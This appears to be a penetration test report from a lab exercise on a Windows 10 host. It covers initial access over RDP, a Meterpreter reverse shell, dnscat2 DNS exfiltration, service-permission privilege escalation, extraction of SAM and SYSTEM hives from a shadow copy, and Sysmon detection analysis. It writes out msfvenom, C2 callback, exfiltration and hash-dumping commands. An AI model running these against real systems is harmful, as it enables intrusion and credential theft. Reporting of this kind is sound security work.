# Penetration Test Report: Acme Corp Internal Network

**Date:** October 05, 2026  
**Tester:** Lillian Griffiths  
**Target Host:** DESKTOP-64LA (Windows 10 Pro)  
**Objective:** Validate internal lateral movement and privilege escalation controls.  

## 1. Executive Summary

The assessment identified a critical misconfiguration in the local security policy that allowed for local privilege escalation from standard user to SYSTEM. Additionally, unencrypted data staging practices were observed. These findings indicate a need for stricter application control policies and encryption requirements for temporary files.

## 2. Methodology

### Phase 1: Initial Access
**Vector:** Compromised User Credentials
**Premise:** A darknet database of compromised credentials including the champuser credentials for the target system. The target system has port 3389 open and listening for RDP connections.

**Commands Used:**
```bash
# Payload Generation
msfvenom -p windows/x64/meterpreter/reverse_https LHOST=10.0.17.24 LPORT=12000 -f exe > rat.exe

# Listener Setup
use exploit/multi/handler
set payload windows/x64/meterpreter/reverse_https
set LHOST 10.0.17.24
set LPORT 12000
exploit
```

**Session Output Analysis:**
Initial access to the system was established via an RDP connection, from which the RAT payload was downloaded and executed. Upon execution, the following Meterpreter session was established from 10.0.17.32 (Windows 10) to 10.0.17.24 (Kali C2). the `getuid` command was used to identify that the compromised account is champuser.  
<img width="621" height="86" alt="image" src="https://github.com/user-attachments/assets/f90d28e3-a122-49fa-ac0c-75ec71fa0f69" />


*   **ID:** 1
*   **Type:** `meterpreter` indicates full-featured agent connection.
*   **User:** `DESKTOP-64LA2VE\champuser` confirms initial foothold as standard user.

### Phase 2: Enumeration
**Modules Executed:**

| Module | Command | Key Findings |
| :--- | :--- | :--- |
| sysinfo | `sysinfo` | Windows 10 Pro, Build 17763, x64 |
| getprivs | `getprivs` | User is not in Administrators group |
| hashdump | `hashdump` | Failed (requires SYSTEM) |
| enumdesktops | `enumdesktops` | Identified interactive and non-interactive desktops accessible to current user |
| ps| `ps` | Lists all running processes. Some such as lsass.exe is running as SYSTEM, which presents a good target to migrate to later. |
| PowerUp | `powershell_execute "Invoke-AllChecks"` | Identified a number of vulnerabilities, including a weak service that can be overwritten by a default user. |  
<img width="449" height="147" alt="image" src="https://github.com/user-attachments/assets/344a9424-be15-4d7a-b5c0-cf6eda1f4b5d" />  
<img width="282" height="235" alt="image" src="https://github.com/user-attachments/assets/f650dd6d-aa29-4e6b-a514-87783bbce335" />  
<img width="467" height="50" alt="image" src="https://github.com/user-attachments/assets/dc58454a-d4f6-460a-9ab9-3cf1e2f1596d" />  
<img width="549" height="193" alt="image" src="https://github.com/user-attachments/assets/da2fb30e-9eb4-47fe-99ae-2ba82660c2ae" />  
<img width="621" height="212" alt="image" src="https://github.com/user-attachments/assets/797c434c-3a2d-40a5-a7e2-5187ddac9f20" />  



**Custom Script:**
Deployed `enum.bat` to gather a large amount of enumeration data about the local machine and network. Output files are stored in C:\temp.

**Staging:**
Data compressed using `execute -f powershell -a "Compress-Archive -Path 'C:\temp' -DestinationPath 'C:\temp\archive.zip'"`.  
<img width="619" height="95" alt="image" src="https://github.com/user-attachments/assets/ac217184-9c2f-47bf-ac8e-610c732003a7" />


### Phase 3: Exfiltration
**Method:** DNS tunneling via dnscat2`
**Justification:** DNS traffic is essential for basic network operations, so firewalls will generally always allow it. There are often high amounts of traffic as well, as DNS is such a commonly used protocol, that tunneling will blend in easily.

<img width="621" height="453" alt="image" src="https://github.com/user-attachments/assets/141220de-b8a4-4f57-8f82-5a4fadec7f02" />
<img width="620" height="233" alt="image" src="https://github.com/user-attachments/assets/f3f1e694-a0b7-4a4d-9b43-52c61de53479" />


**Detection Risk:**
High volume of DNS requests from a single system may trigger IDS signatures for tunneling tools.

**Verification on C2:**
```
$ execute -f powershell -a “.\dnscat2-v0.07-client-win32.exe –dns server=10.0.17.24,port=53”
[+] Session established
$ session -i 1
$ download C:/temp/archive.zip
$ unzip archive.zip
$ cat temp/arp.txt

```  
<img width="569" height="644" alt="image" src="https://github.com/user-attachments/assets/b4a136c5-dd31-4da8-a3ee-404ac09d5318" />

### Phase 4: Privilege Escalation
**Vulnerability:** PowerUp vulnerability scanner was used to locate a number of vulnerabilities, including a service with a writable path.  
**Root Cause:** The service allows standard users to write the directory is stored in, allowing the legitimate binary to be replaced with a malicious one.  
**Exploit Mechanism:** Using the windows/local/service_permissions module in Metasploit, the binary was replaced with a RAT, which was run as SYSTEM when the service started.  
<img width="622" height="182" alt="image" src="https://github.com/user-attachments/assets/d08814c7-03c3-4cd6-acda-27c1713694d2" />
s

**Verification:**
```bash
meterpreter > getuid
Server username: NT AUTHORITY\SYSTEM
```

**C2 Verification (vssadmin):**
```bash
meterpreter > shell
Microsoft Windows [Version 10.0.19045.3803]
C:\Windows\system32>vssadmin list shadows
shadowset {a1b2c3d4-...} created at: 2023-10-12T14:30:00.1234567Z
```
<img width="621" height="389" alt="image" src="https://github.com/user-attachments/assets/0f0ed0a6-6988-4c03-8e7b-6a5c87521955" />


### Shadow Copy Exfiltration
The shadow copy path must first be symlinked to a path that is downloadable with Meterpreter. Then, using the download command in the Meterpreter shell, the shadow copy can be exfiltrated to the C2 server.
```
mklink /d C:\shadow \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\

download C:\shadow\Windows\System32\config\SAM C:\Users\Public\SAM
download C:\shadow\Windows\System32\config\SYSTEM C:\Users\Public\SYSTEM
```  
<img width="622" height="312" alt="image" src="https://github.com/user-attachments/assets/083db773-2855-43d2-b919-c242cadbed4e" />



Once on the C2 server, the hashes can be dumped with `impacket-secretsdump -sam SAM -system SYSTEM LOCAL`  
<img width="619" height="162" alt="image" src="https://github.com/user-attachments/assets/00e92af7-0ffe-4f16-ba1b-fc47d57dd402" />


### Phase 5: Log Analysis
**Sysmon Event ID 1 Findings:**

**NOTE: Copy and paste your Sysmon logs into Claude and have it format it like the table below.**

| Timestamp | Process | Parent | Command Line |
| :--- | :--- | :--- | :--- |
| 04:24:28 | `userinit.exe` | `winlogon.exe` | `C:\Windows\system32\userinit.exe` |
| 04:30:32 | `rat.exe` | `explorer.exe` | `C:\champuser\Downloads\rat.exe` | 
| 04:30:40 | `powershell.exe` | `rat.exe` | `powershell.exe -EncodedCommand JgAoAFsAcwBjAHIAaQBwAHQAYgBsAG8AYwBrAf0AOg -InputFormat None` | 
| 05:36:32 | `WMIC.exe` | `cmd.exe` | `wmic shadowcopy call create Volume=”C:\”` |
| 04:55:18 | `dnscat2-v0.07-client-win32.exe` | `explorer.exe` | `C:\Users\champuser\Downloads\dnscat2-v0.07-client-win32\dnscat2-v0.07-client-win32.exe` |

**Analysis:**  
The initial RDP connection spawned `userinit.exe` from `winlogon.exe`. `userinit.exe` then spawns `explorer.exe` This on its own does not specifically indicate compromise, just that a user has logged on. However, `rat.exe` was spawned from `explorer.exe`, which is a strong indicator of compromise. `rat.exe` then spawned `Powershell.exe`. The PowerShell command was encoded, which may be detected by Sigma rules, as there are dedicated rules that catch any powershell commands that are encoded with -EncodedCommand.

When `WMIC.exe` was spawned by `cmd.exe` with the command to make a shadow copy of the C:\ drive, this would likely be flagged immediately, as it is an indicator that an attacker is exfiltrating the volume to extract password hashes.

Additionally, when `explorer.exe` spawned the dnscat2 process and was logged, this would likely trigger an alert if good logging rules are set up, as dnscat is a known tool used for data exfiltration.
## 3. Recommendations

1.  Restrict RDP access on all systems. If RDP is not necessary for legitimate users, port 3389 should be closed. As compromised credentials lead to this breach, I also recommend that password change policies be implemented to reduce the impact of credential leaks.
2.  Enable PowerShell Script Block Logging to capture encoded commands.
3.  Ensure proper access controls are in place for service executable paths, so they cannot be replaced with malicious binaries.
